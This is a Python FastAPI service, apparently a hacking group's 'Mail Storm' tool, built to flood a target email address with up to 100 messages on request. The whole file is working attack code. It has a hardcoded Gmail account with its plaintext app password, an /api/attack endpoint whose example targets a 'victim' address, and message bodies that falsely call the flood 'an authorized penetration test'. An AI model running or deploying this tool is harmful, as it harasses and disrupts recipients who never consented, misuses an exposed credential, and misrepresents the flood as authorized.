#!/usr/bin/env python3
"""
DarkRoot Mail Storm API v3.0
Cradite By: DarkNet Cyber Force BD
Author: TAMIM
"""

import os, random, time, asyncio, urllib.parse
from fastapi import FastAPI, HTTPException, Query
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import smtplib
import uvicorn

SMTP_CONFIG = {
    "host": "smtp.gmail.com",
    "port": 587,
    "username": "muslimcybersquad@gmail.com",
    "password": "erbd tqcs dcka bwkq",
}
MAX_EMAILS = 100

app = FastAPI(title="DarkRoot Mail Storm API", version="3.0")

def _create_smtp():
    s = smtplib.SMTP(SMTP_CONFIG["host"], SMTP_CONFIG["port"], timeout=10)
    s.starttls()
    s.login(SMTP_CONFIG["username"], SMTP_CONFIG["password"])
    return s

def _send_one(server, to, subject, body):
    try:
        msg = MIMEMultipart()
        msg["From"] = SMTP_CONFIG["username"]
        msg["To"] = to
        msg["Subject"] = subject
        msg.attach(MIMEText(body, "plain"))
        server.sendmail(SMTP_CONFIG["username"], to, msg.as_string())
        return True
    except:
        return False

def _run_attack(target, time_val, method):
    """Core attack function"""
    # time_val = কতগুলো ইমেইল পাঠাবে
    try:
        count = min(int(time_val), MAX_EMAILS)
    except:
        count = 10
    if count < 1: count = 1

    # method অনুযায়ী সাবজেক্ট/বডি সেট
    if method.lower() == "email":
        subject = "Security Alert - DarkNet Cyber Force BD"
        body = f"Target: {target}\nCradite By: DarkNet Cyber Force BD\nThis is an authorized penetration test."
    elif method.lower() == "sms":
        subject = "SMS Alert - DarkNet Cyber Force BD"
        body = f"SMS target: {target}\nCradite By: DarkNet Cyber Force BD"
    elif method.lower() == "flood":
        subject = "Flood Attack - DarkNet Cyber Force BD"
        body = f"Flood target: {target}\nCradite By: DarkNet Cyber Force BD"
    else:
        subject = f"Attack - {method} - DarkNet Cyber Force BD"
        body = f"Target: {target}\nMethod: {method}\nCradite By: DarkNet Cyber Force BD"

    server = _create_smtp()
    sent = 0
    for i in range(1, count + 1):
        full_subject = f"{subject} - ID:{random.randint(10000,99999)}"
        if _send_one(server, target, full_subject, body):
            sent += 1
        if i < count:
            time.sleep(2)
    server.quit()
    return sent, count

@app.get("/")
async def root():
    return {
        "status": "running",
        "credit": "DarkNet Cyber Force BD",
        "usage": "/api/attack?target=TARGET_EMAIL&time=NUMBER&method=EMAIL"
    }

@app.get("/api/attack")
async def attack(
    target: str = Query(..., description="Target email address"),
    time: str = Query("10", description="Number of emails to send"),
    method: str = Query("email", description="Attack method (email/sms/flood)")
):
    """
    Launch an attack
    
    Example:
    /api/attack?target=victim@example.com&time=20&method=email
    """
    try:
        sent, total = _run_attack(target, time, method)
        return {
            "status": "success",
            "target": target,
            "time": time,
            "method": method,
            "sent": sent,
            "total": total,
            "credit": "DarkNet Cyber Force BD"
        }
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/health")
async def health():
    try:
        s = _create_smtp(); s.quit()
        smtp_ok = True
    except:
        smtp_ok = False
    return {
        "status": "ok" if smtp_ok else "degraded",
        "smtp_connected": smtp_ok,
        "version": "3.0",
        "credit": "DarkNet Cyber Force BD"
    }

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    uvicorn.run(app, host="0.0.0.0", port=port, log_level="info")
